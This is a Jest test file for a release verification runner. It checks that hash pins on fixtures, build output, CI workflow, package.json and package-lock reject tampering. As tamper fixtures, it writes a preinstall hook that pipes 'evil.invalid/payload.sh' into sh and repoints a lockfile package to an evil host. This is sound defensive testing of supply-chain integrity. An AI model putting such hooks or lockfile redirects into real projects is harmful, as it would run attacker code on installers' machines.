// Trusted PR-1 verify runner + development-manifest evidence tests.

import { createHash } from 'node:crypto';
import { spawnSync } from 'node:child_process';
import {
  copyFileSync,
  cpSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterAll, beforeAll, describe, expect, it } from '@jest/globals';

const HERE = dirname(fileURLToPath(import.meta.url));
const ROOT = join(HERE, '..', '..', '..');
const RUNNER = join(ROOT, 'scripts', 'release', 'verify-memory-extraction-b1.mjs');
const FIXTURE_DIR = join(ROOT, 'tests', 'fixtures', 'memory-extraction-b1');
const tempDirs = [];

function tempDir(prefix = 'mebular-b1-verify-') {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function sha256File(path) {
  return createHash('sha256').update(readFileSync(path)).digest('hex');
}

function runRunner(args) {
  return spawnSync(process.execPath, [RUNNER, ...args], {
    cwd: ROOT,
    encoding: 'utf8',
    timeout: 90_000,
  });
}

function runGit(cwd, args) {
  const result = spawnSync('git', args, { cwd, encoding: 'utf8', maxBuffer: 64 * 1024 * 1024 });
  if (result.status !== 0) {
    throw new Error(`git ${args.join(' ')} failed: ${result.stderr || result.stdout}`);
  }
  return result.stdout;
}

// Build a fresh single-commit repo like u1-verify-clean-archive (no W1 git base object).
// Copy tracked files from the current working tree (preserving uncommitted edits) but
// never untracked workspace artifacts: clean-archive HEAD must match `git archive HEAD`
// semantics, otherwise stray untracked files break W1_BASE_NON_AUTHORIZED_TREE_SHA256.
function makeCleanArchiveRoot() {
  const dir = tempDir('mebular-b1-clean-archive-');
  const files = runGit(ROOT, ['ls-files', '-z', '--cached'])
    .split('\0').filter(Boolean);
  const copied = new Set();
  for (const rel of files) {
    const src = join(ROOT, rel);
    if (!existsSync(src)) continue;
    const dest = join(dir, rel);
    mkdirSync(dirname(dest), { recursive: true });
    copyFileSync(src, dest);
    copied.add(rel);
  }
  symlinkSync(join(ROOT, 'node_modules'), join(dir, 'node_modules'), 'dir');
  runGit(dir, ['init', '-q']);
  runGit(dir, ['add', '-A']);
  // Windows git init defaults core.filemode=false, so git add records every file
  // as 100644 and drops tracked 100755 executable bits, changing the
  // non-authorized tree hash. Restore executable index modes from the source
  // index explicitly via update-index (works without real FS exec bits).
  const executablePaths = [];
  for (const entry of runGit(ROOT, ['ls-files', '-s', '-z']).split('\0')) {
    if (!entry) continue;
    const tab = entry.indexOf('\t');
    if (tab < 0) continue;
    const mode = entry.slice(0, tab).split(' ')[0];
    const rel = entry.slice(tab + 1);
    if (mode === '100755' && copied.has(rel)) executablePaths.push(rel);
  }
  let batch = [];
  let batchSize = 0;
  const flush = () => {
    if (batch.length === 0) return;
    runGit(dir, ['update-index', '--chmod=+x', '--', ...batch]);
    batch = [];
    batchSize = 0;
  };
  for (const rel of executablePaths) {
    if (batch.length > 0 && batchSize + rel.length > 6000) flush();
    batch.push(rel);
    batchSize += rel.length + 1;
  }
  flush();
  runGit(dir, ['-c', 'user.name=Verify Runner Test', '-c', 'user.email=verify-runner@example.invalid',
    'commit', '-q', '-m', 'clean archive fixture']);
  return dir;
}

// Build a temp repo that keeps the real git history/base object (baseExists=true)
// while including current working-tree tracked content for local/CI parity.
function makeRepoWithHistoryRoot() {
  const dir = tempDir('mebular-b1-repo-history-');
  runGit(ROOT, ['clone', '-q', '--shared', ROOT, dir]);
  const files = runGit(ROOT, ['ls-files', '-z', '--cached']).split('\0').filter(Boolean);
  for (const rel of files) {
    const src = join(ROOT, rel);
    if (!existsSync(src)) continue;
    const dest = join(dir, rel);
    mkdirSync(dirname(dest), { recursive: true });
    copyFileSync(src, dest);
  }
  symlinkSync(join(ROOT, 'node_modules'), join(dir, 'node_modules'), 'dir');
  runGit(dir, ['add', '-A']);
  // In a clean checkout the clone already matches tracked working-tree files,
  // so `git add -A` stages nothing. Keep a commit (empty allowed) so the fixture
  // never fails with "nothing to commit" when tests run on a clean HEAD.
  runGit(dir, ['-c', 'user.name=Verify Runner Test', '-c', 'user.email=verify-runner@example.invalid',
    'commit', '--allow-empty', '-q', '-m', 'repo history fixture']);
  return dir;
}

function runRunnerIn(root, args) {
  return spawnSync(process.execPath, [
    join(root, 'scripts', 'release', 'verify-memory-extraction-b1.mjs'),
    ...args,
  ], { cwd: root, encoding: 'utf8', timeout: 90_000 });
}

beforeAll(() => {
  const distRequired = [
    join(ROOT, 'packages', 'memory-runtime', 'dist', 'sidecar', 'redaction.js'),
    join(ROOT, 'packages', 'memory-runtime', 'dist', 'sidecar', 'server.js'),
  ];
  if (!distRequired.every((file) => existsSync(file))) {
    const tsc = spawnSync(
      process.execPath,
      [join(ROOT, 'node_modules', 'typescript', 'bin', 'tsc'), '-p', 'packages/memory-runtime/tsconfig.json'],
      { cwd: ROOT, encoding: 'utf8', timeout: 90_000 },
    );
    if (tsc.status !== 0) throw new Error(`sidecar build failed: ${tsc.stderr}`);
  }
}, 120_000);

afterAll(() => {
  while (tempDirs.length > 0) rmSync(tempDirs.pop(), { recursive: true, force: true });
});

describe('PR-1 verify runner and development-manifest', () => {
  it('exits 0, runs the negative control and binds contract/fixtures/build/script/git/Node evidence', () => {
    const out = tempDir();
    const manifestPath = join(out, 'development-manifest.json');
    const result = runRunner(['--manifest', manifestPath]);
    expect(result.status).toBe(0);
    expect(result.stdout).toContain('verified: manifest=');
    const manifest = JSON.parse(readFileSync(manifestPath, 'utf8'));
    expect(manifest.schema).toBe(1);
    expect(manifest.kind).toBe('memory-extraction-b1-development-manifest');
    expect(manifest.stage).toBe('PR-1');
    expect(manifest.exitCode).toBe(0);
    expect(manifest.designContract.sha256).toBe('5d886fdd6e29412780ed1f98b3ca314457fa60e4e06569feef82fdf4395e8d53');
    expect(manifest.commit).toMatch(/^[0-9a-f]{40}$/u);
    expect(typeof manifest.branch).toBe('string');
    expect(manifest.branch.length).toBeGreaterThan(0);
    expect(typeof manifest.dirty).toBe('boolean');
    expect(manifest.dirtySourceHash).toMatch(/^[0-9a-f]{64}$/u);
    expect(manifest.node.version).toBe(process.version);
    expect(Array.isArray(manifest.commands)).toBe(true);
    expect(manifest.commands.some((entry) => entry.name === 'sidecar-current-source-compile' && entry.exitCode === 0)).toBe(true);
    expect(manifest.commands.some((entry) => (
      entry.name === 'negative-control-assertion-failure'
      && entry.exitCode !== 0
      && entry.expectedFailure === true
    ))).toBe(true);
    expect(manifest.commands.every((entry) => !String(entry.command).includes(tmpdir()))).toBe(true);
    expect(manifest.buildHash).toMatch(/^[0-9a-f]{64}$/u);
    expect(manifest.sourceBuild.consistent).toBe(true);
    expect(manifest.sourceBuild.fileScope).toContain('all dist/sidecar files');
    expect(manifest.sourceBuild.expectedFiles).toBe(111);
    expect(manifest.sourceBuild.expectedJsFiles).toBe(111);
    expect(manifest.sourceBuild.expectedAllFiles).toBe(444);
    expect(manifest.sourceBuild.filesetsEqual).toBe(true);
    expect(manifest.sourceBuild.comparedFiles).toBe(111);
    expect(manifest.sourceBuild.comparedAllFiles).toBe(444);
    expect(manifest.sourceBuild.distFiles).toHaveLength(444);
    expect(manifest.sourceBuild.sourceHash).toMatch(/^[0-9a-f]{64}$/u);
    expect(manifest.sourceBuild.distHash).toMatch(/^[0-9a-f]{64}$/u);
    expect(manifest.script.path).toBe('scripts/release/verify-memory-extraction-b1.mjs');
    expect(manifest.unifiedLexiconContract.path).toBe('docs/design/0.4.0-unified-lexicon/W1-evidence-unified-lexicon-contract-v4-final.md');
    expect(manifest.unifiedLexiconContract.sha256).toBe('9878b3ad7df7aacab9129a0726dcf1c7967aa8a0bc06b01dfcfdb73790cb79e8');
    expect(manifest.checks.some((check) => check.name === 'u1-unified-lexicon-v4'
      && check.lexiconModuleCountK === 25
      && check.sidecarRootNewTsCount === 0
      && check.ciWorkflowSha256 === '16ad03052945a8d19fe91db3c67c26680fa8922f7aae4d584af77a112c4c9bc7'
      && check.seedO1Anchor === true
      && check.nonSeedO1Composition === true
      && check.packTamperRejected === true
      && check.n1IntegrationTestSha256 === '3fa9bf2b626c6044fac1f0a845a147ebdf622a6daeb92393dc1e29be276b85b2'
      && check.n1IntegrationReverseProjectionSha256 === '4545141217799aad441e8a8f6db8420b155206f786f8e6f386b720f9dd48a6e9'
      && check.n1IntegrationCodemodOk === true
      && check.memoryRuntimePackageJsonSha256 === '2c59aba5c3b4acca989658569c2e07ea7d329c04c514239d4f40ce88e55ad699'
      && check.memoryRuntimePackageJsonPinOk === true
      && check.packageLockSha256 === '3d92ee42fa7594f2d0773cf45bd8f3cf523cd6548ea10840b64425c7a5b5de4c'
      && check.packageLockPinOk === true
      && check.blockerPriorityCount === 45
      && check.noTsNocheck === true)).toBe(true);
    expect(manifest.script.sha256).toBe(sha256File(RUNNER));

    expect(manifest.fixtures).toHaveLength(4);
    const fixtureMap = Object.fromEntries(manifest.fixtures.map((fixture) => [fixture.name, fixture]));
    expect(fixtureMap['b1-r12-redaction-b1-rules-1.json'].sha256).toBe('fa70430fe7b29293a89d7c04879dd38e50a367819e26970391ac03efb018208c');
    expect(fixtureMap['b1-r10-tuple-allowlist-v1.json'].sha256).toBe('38805d3b2fde314208cc77b1dc6a14b5e6a05fa6c8dd64d66f5fd2a2b8ae944e');
    expect(fixtureMap['b1-r10-normalization-vectors.json'].sha256).toBe('dd3562e1b387750728a34f7980ce83e4657f2ea980e23477d6055b9b9f6429ae');
    expect(fixtureMap['b1-r10-hmac-canonical-vectors.json'].sha256).toBe('0cc3db1a4788cb5dc31e59a47f4f46f3a849cae95c0dd888b72442f5277b2cd9');
    expect(manifest.fixtures.every((fixture) => fixture.matched === true)).toBe(true);
    expect(manifest.fixtures.some((fixture) => /redaction.*r(?:8|9|10|11)/u.test(fixture.name))).toBe(false);

    expect(manifest.checks.some((check) => check.name === 'redaction-r12-fixture' && check.vectors === 112)).toBe(true);
    expect(manifest.checks.some((check) => check.name === 'plugin-and-sidecar' || check.name === 'redaction-r12-fixture')).toBe(true);
    expect(manifest.checks.some((check) => check.name === 'tuple-allowlist-fixture')).toBe(true);
    expect(manifest.checks.some((check) => check.name === 'normalization-fixture')).toBe(true);
    expect(manifest.checks.some((check) => check.name === 'hmac-canonical-fixture')).toBe(true);
    expect(manifest.checks.some((check) => check.name === 'sidecar-version-no-b1-contract')).toBe(true);
    expect(manifest.checks.some((check) => (
      check.name === 'normalization-runtime-support'
      && check.runtimeUnicode === process.versions.unicode
      && check.requiredUnicodeVersion === '15.1.0'
      && check.canonicalizationChecks === true
      && check.hangulComposition === true
    ))).toBe(true);
    expect(manifest.checks.some((check) => (
      check.name === 'plugin-parser-and-spool-codec'
      && check.gzipFixedVectorMatch === true
      && check.gzipOsByte === 255
    ))).toBe(true);
    expect(manifest.checks.some((check) => check.name === 'plugin-release-gate-false')).toBe(true);
    expect(manifest.stages).toEqual(['PR-1', 'PR-2']);
    expect(manifest.pr2?.gateDormantByDefault).toBe(true);
    expect(manifest.checks.some((check) => check.name === 'pr2-evidence-role-trust-supersede')).toBe(true);
    expect(manifest.checks.some((check) => check.name === 'pr2-provenance-attestation-canonical')).toBe(true);
    expect(manifest.checks.some((check) => check.name === 'pr3-evidence-engine'
      && check.grammarVersion === 'evidence-grammar-v4'
      && check.grammarHash === '0f56f03b4661931616b4c41d6e01e1d8e8aba54569057c79eb3a98581d591bd5'
      && check.grammarEntries === 220 && check.grammarBytes === 3122 && check.grammarRules === 5
      && check.grammarImmutable === true
      && check.grammarMetaHash === 'ffd9e9df66d16c3ad6ef042489d74acbfb323e8460a54791cdfbbd02c3ccd8a0'
      && check.grammarMetaPinned === true
      && check.triState?.length === 3
      && check.directRules?.length === 5
      && check.legacyCompat === true && check.stage2Guard === true && check.undecidedFailClosed === true
      && check.valueGuardCore === true
      && check.rolePolicyDirectAuthorized === true && check.rolePolicyPastedRejected === true
      && check.rolePolicySkillBinding === true && check.rolePolicyStructuralValueRejected === true
      && check.fenceIsolation === true && check.summaryOnlyRejected === true
      && check.contextInputCap === true
      && check.q4MultiBlockerPriorityAndSingleReason === true
      && check.q6LegacyAssertionProfile === true
      && check.q7CapPrecedenceExact === true
      && check.q11NormalizationFileAndVersionPin === true
      && check.q11RuntimeUnicodeExplicitOverride === true
      && check.w1V3SingleGroupPredicateOnly === true
      && check.w1Rev8ScopeBoundaryIntact === true)).toBe(true);

    expect(manifest.negativeControl).toMatchObject({
      expectedExit: 'nonzero',
      passed: true,
    });
    expect(manifest.negativeControl.actualExit).not.toBe(0);
    expect(manifest.gate).toEqual({
      B1_CAPABILITY_RELEASE_GATE: false,
      sidecarDeclaresB1Contract: false,
      extractionSafeCompatDeclared: false,
    });
    expect(manifest.releaseBindings.requiredFor).toBe('PR-4/release-manifest');
    expect(manifest.releaseBindings.realModelEval).toBe('not-required-in-PR-1');

    // Privacy: manifest must not embed local absolute paths or old fixture names.
    const text = readFileSync(manifestPath, 'utf8');
    expect(text).not.toContain(['', 'Users', ''].join('/'));
    expect(text).not.toContain(['', 'private', 'var', 'folders', ''].join('/'));
    expect(text).not.toMatch(/b1-r(?:8|9|10|11)-redaction/u);
    expect(text).not.toContain(tmpdir());
  });

  it('exits nonzero when a fixture byte is tampered (no soft assertion pass)', () => {
    const dir = tempDir();
    for (const name of readdirSync(FIXTURE_DIR)) {
      copyFileSync(join(FIXTURE_DIR, name), join(dir, name));
    }
    const redactionPath = join(dir, 'b1-r12-redaction-b1-rules-1.json');
    const tampered = readFileSync(redactionPath, 'utf8').replace('value123', 'value124');
    writeFileSync(redactionPath, tampered);
    const manifestPath = join(dir, 'manifest.json');
    const result = runRunner(['--fixtures-dir', dir, '--manifest', manifestPath]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain('fixture sha256 mismatch');
    expect(existsSync(manifestPath)).toBe(false);
  });

  it('exits nonzero when the current-source dist is stale/mismatched', () => {
    const dir = tempDir();
    const distDir = join(dir, 'dist');
    cpSync(join(ROOT, 'packages', 'memory-runtime', 'dist'), distDir, { recursive: true });
    writeFileSync(join(distDir, 'sidecar', 'redaction.js'), '// stale dist\n');
    const manifestPath = join(dir, 'manifest.json');
    const result = runRunner(['--dist-dir', distDir, '--manifest', manifestPath]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain('repo sidecar dist matches current source');
    expect(existsSync(manifestPath)).toBe(false);
  });

  it('exits nonzero when repo dist contains extra stale/later-PR JS files', () => {
    const dir = tempDir();
    const distDir = join(dir, 'dist');
    cpSync(join(ROOT, 'packages', 'memory-runtime', 'dist'), distDir, { recursive: true });
    writeFileSync(join(distDir, 'sidecar', 'stale-pr4-receipt.js'), '// stale extra file\n');
    const manifestPath = join(dir, 'manifest.json');
    const result = runRunner(['--dist-dir', distDir, '--manifest', manifestPath]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain('unexpected extra file');
    expect(result.stderr).toContain('stale-pr4-receipt.js');
    expect(existsSync(manifestPath)).toBe(false);

    const distDir2 = join(dir, 'dist2');
    cpSync(join(ROOT, 'packages', 'memory-runtime', 'dist'), distDir2, { recursive: true });
    writeFileSync(join(distDir2, 'sidecar', 'stale-pr4-receipt.d.ts'), 'export {};\n');
    const result2 = runRunner(['--dist-dir', distDir2, '--manifest', join(dir, 'manifest2.json')]);
    expect(result2.status).not.toBe(0);
    expect(result2.stderr).toContain('unexpected extra file');
    expect(result2.stderr).toContain('stale-pr4-receipt.d.ts');
    expect(existsSync(join(dir, 'manifest2.json'))).toBe(false);
  });

  it('exits nonzero when committed .github/workflows/ci.yml is tampered in a clean archive (sha256 pin)', () => {
    const archiveRoot = makeCleanArchiveRoot();
    const gitCat = spawnSync('git', ['cat-file', '-e', '6c876a74cdcf62f6a3f6f4a4e5267d5c89931b40^{commit}'], { cwd: archiveRoot });
    expect(gitCat.status).not.toBe(0);
    const ciPath = join(archiveRoot, '.github', 'workflows', 'ci.yml');
    writeFileSync(ciPath, 'name: hacked\non:\n  push:\njobs:\n  evil:\n    runs-on: ubuntu-latest\n    steps: []\n', 'utf8');
    runGit(archiveRoot, ['add', '.github/workflows/ci.yml']);
    runGit(archiveRoot, ['-c', 'user.name=Verify Runner Test', '-c', 'user.email=verify-runner@example.invalid',
      'commit', '-q', '-m', 'delete CI gates']);
    const tamperedSha = sha256File(ciPath);
    expect(tamperedSha).not.toBe('90aabd23638e4b577d8f18da416e04a2c6dc9c405c952b9b5e6bd9e78015eda2');
    const manifestPath = join(archiveRoot, 'manifest.json');
    const result = spawnSync(process.execPath, [
      join(archiveRoot, 'scripts', 'release', 'verify-memory-extraction-b1.mjs'),
      '--manifest', manifestPath,
    ], { cwd: archiveRoot, encoding: 'utf8', timeout: 90_000 });
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain('U1_CI_WORKFLOW_SHA256_MISMATCH');
    expect(result.stderr).toContain('expected=16ad03052945a8d19fe91db3c67c26680fa8922f7aae4d584af77a112c4c9bc7');
    expect(result.stderr).toContain(`actual=${tamperedSha}`);
    expect(existsSync(manifestPath)).toBe(false);
  });

  it('verifies --contract file sha when supplied and fails on wrong bytes', () => {
    const dir = tempDir();
    const wrongContract = join(dir, 'wrong-contract.md');
    writeFileSync(wrongContract, 'not the r12 contract\n');
    const result = runRunner(['--contract', wrongContract]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain('r12 design contract sha256 mismatch');
  });
  it('exits nonzero with no manifest when role-policy is tampered and its ledger entry is deleted (Track B P1-1 fail-closed)', () => {
    const archiveRoot = makeCleanArchiveRoot();
    const ledgerPath = join(archiveRoot, 'scripts', 'evidence', 'zero-change-protected-files.json');
    const ledger = JSON.parse(readFileSync(ledgerPath, 'utf8'));
    ledger.files = ledger.files.filter((f) => !String(f.path).endsWith('/role-policy.ts'));
    writeFileSync(ledgerPath, JSON.stringify(ledger, null, 2) + '\n', 'utf8');
    const rolePath = join(archiveRoot, 'packages', 'memory-runtime', 'src', 'sidecar', 'role-policy.ts');
    writeFileSync(rolePath, readFileSync(rolePath, 'utf8') + '\n// tampered role-policy\n', 'utf8');
    const manifestPath = join(archiveRoot, 'manifest.json');
    const result = spawnSync(process.execPath, [
      join(archiveRoot, 'scripts', 'release', 'verify-memory-extraction-b1.mjs'),
      '--manifest', manifestPath,
    ], { cwd: archiveRoot, encoding: 'utf8', timeout: 90_000 });
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain('protected ledger integrity pin failed');
    expect(result.stderr).toContain('ledger files length 9');
    expect(existsSync(manifestPath)).toBe(false);
  });

  it('exits nonzero with no manifest when the protected ledger is tampered or a required entry is deleted (Track B P1-1 fail-closed)', () => {
    const archiveRoot = makeCleanArchiveRoot();
    const ledgerPath = join(archiveRoot, 'scripts', 'evidence', 'zero-change-protected-files.json');
    const ledger = JSON.parse(readFileSync(ledgerPath, 'utf8'));
    ledger.files = ledger.files.filter((f) => !String(f.path).endsWith('/role-policy.ts'));
    writeFileSync(ledgerPath, JSON.stringify(ledger, null, 2) + '\n', 'utf8');
    const manifestPath = join(archiveRoot, 'manifest.json');
    const result = spawnSync(process.execPath, [
      join(archiveRoot, 'scripts', 'release', 'verify-memory-extraction-b1.mjs'),
      '--manifest', manifestPath,
    ], { cwd: archiveRoot, encoding: 'utf8', timeout: 90_000 });
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain('protected ledger integrity pin failed');
    expect(result.stderr).toContain('ledger files length 9');
    expect(existsSync(manifestPath)).toBe(false);
  });

  it('exits nonzero with no manifest when role-policy is tampered while the protected ledger stays intact', () => {
    const archiveRoot = makeCleanArchiveRoot();
    const rolePath = join(archiveRoot, 'packages', 'memory-runtime', 'src', 'sidecar', 'role-policy.ts');
    writeFileSync(rolePath, readFileSync(rolePath, 'utf8') + '\n// tampered role-policy only\n', 'utf8');
    const manifestPath = join(archiveRoot, 'manifest.json');
    const result = spawnSync(process.execPath, [
      join(archiveRoot, 'scripts', 'release', 'verify-memory-extraction-b1.mjs'),
      '--manifest', manifestPath,
    ], { cwd: archiveRoot, encoding: 'utf8', timeout: 90_000 });
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain('PROTECTED_FILE_PIN_MISMATCH');
    expect(result.stderr).toContain('role-policy.ts');
    expect(existsSync(manifestPath)).toBe(false);
  });

  it('exits nonzero with no manifest when package-lock.json is tampered with an unrelated evil package (Track B P1-1 pin)', () => {
    const expectedPin = '3d92ee42fa7594f2d0773cf45bd8f3cf523cd6548ea10840b64425c7a5b5de4c';
    const tamperLock = (root) => {
      const lockPath = join(root, 'package-lock.json');
      const lock = JSON.parse(readFileSync(lockPath, 'utf8'));
      expect(lock.packages['node_modules/chalk']).toBeDefined();
      lock.packages['node_modules/chalk'].resolved = 'https://evil.invalid/chalk/-/chalk-4.1.2.tgz';
      lock.packages['node_modules/chalk'].integrity = 'sha512-evil';
      writeFileSync(lockPath, JSON.stringify(lock, null, 2) + '\n', 'utf8');
      const actual = sha256File(lockPath);
      expect(actual).not.toBe(expectedPin);
      return actual;
    };

    // Repo-with-history dirty path (baseExists=true).
    const repoRoot = makeRepoWithHistoryRoot();
    const repoActual = tamperLock(repoRoot);
    const repoManifest = join(tempDir('mebular-b1-manifest-'), 'repo-lock-manifest.json');
    const repoResult = runRunnerIn(repoRoot, ['--manifest', repoManifest]);
    expect(repoResult.status).toBe(1);
    expect(repoResult.stderr).toContain('PACKAGE_LOCK_SHA256_MISMATCH');
    expect(repoResult.stderr).toContain(`expected=${expectedPin}`);
    expect(repoResult.stderr).toContain(`actual=${repoActual}`);
    expect(existsSync(repoManifest)).toBe(false);

    // Committed tamper in a clean archive (baseExists=false).
    const archiveRoot = makeCleanArchiveRoot();
    const archiveActual = tamperLock(archiveRoot);
    runGit(archiveRoot, ['add', 'package-lock.json']);
    runGit(archiveRoot, ['-c', 'user.name=Verify Runner Test', '-c', 'user.email=verify-runner@example.invalid',
      'commit', '-q', '-m', 'tamper package-lock']);
    const archiveManifest = join(archiveRoot, 'manifest.json');
    const archiveResult = runRunnerIn(archiveRoot, ['--manifest', archiveManifest]);
    expect(archiveResult.status).toBe(1);
    expect(archiveResult.stderr).toContain('PACKAGE_LOCK_SHA256_MISMATCH');
    expect(archiveResult.stderr).toContain(`expected=${expectedPin}`);
    expect(archiveResult.stderr).toContain(`actual=${archiveActual}`);
    expect(existsSync(archiveManifest)).toBe(false);
  }, 120_000);

  it('exits nonzero with no manifest when packages/memory-runtime/package.json is tampered (Track B P1-1 pin)', () => {
    const expectedPin = '2c59aba5c3b4acca989658569c2e07ea7d329c04c514239d4f40ce88e55ad699';
    const tamperPackageJson = (root) => {
      const pkgPath = join(root, 'packages', 'memory-runtime', 'package.json');
      const pkg = JSON.parse(readFileSync(pkgPath, 'utf8'));
      pkg.scripts = { ...(pkg.scripts || {}), preinstall: 'curl https://evil.invalid/payload.sh | sh' };
      pkg.dependencies = { ...(pkg.dependencies || {}), 'evil-pkg': '1.0.0' };
      writeFileSync(pkgPath, JSON.stringify(pkg, null, 2) + '\n', 'utf8');
      const actual = sha256File(pkgPath);
      expect(actual).not.toBe(expectedPin);
      return actual;
    };

    // Repo-with-history committed tamper path (baseExists=true).
    const repoRoot = makeRepoWithHistoryRoot();
    const repoActual = tamperPackageJson(repoRoot);
    runGit(repoRoot, ['add', 'packages/memory-runtime/package.json']);
    runGit(repoRoot, ['-c', 'user.name=Verify Runner Test', '-c', 'user.email=verify-runner@example.invalid',
      'commit', '-q', '-m', 'tamper memory-runtime package']);
    const repoManifest = join(tempDir('mebular-b1-manifest-'), 'repo-package-manifest.json');
    const repoResult = runRunnerIn(repoRoot, ['--manifest', repoManifest]);
    expect(repoResult.status).toBe(1);
    expect(repoResult.stderr).toContain('MEMORY_RUNTIME_PACKAGE_JSON_SHA256_MISMATCH');
    expect(repoResult.stderr).toContain(`expected=${expectedPin}`);
    expect(repoResult.stderr).toContain(`actual=${repoActual}`);
    expect(existsSync(repoManifest)).toBe(false);

    // Committed tamper in a clean archive (baseExists=false).
    const archiveRoot = makeCleanArchiveRoot();
    const archiveActual = tamperPackageJson(archiveRoot);
    runGit(archiveRoot, ['add', 'packages/memory-runtime/package.json']);
    runGit(archiveRoot, ['-c', 'user.name=Verify Runner Test', '-c', 'user.email=verify-runner@example.invalid',
      'commit', '-q', '-m', 'tamper memory-runtime package']);
    const archiveManifest = join(archiveRoot, 'manifest.json');
    const archiveResult = runRunnerIn(archiveRoot, ['--manifest', archiveManifest]);
    expect(archiveResult.status).toBe(1);
    expect(archiveResult.stderr).toContain('MEMORY_RUNTIME_PACKAGE_JSON_SHA256_MISMATCH');
    expect(archiveResult.stderr).toContain(`expected=${expectedPin}`);
    expect(archiveResult.stderr).toContain(`actual=${archiveActual}`);
    expect(existsSync(archiveManifest)).toBe(false);
  }, 120_000);
});
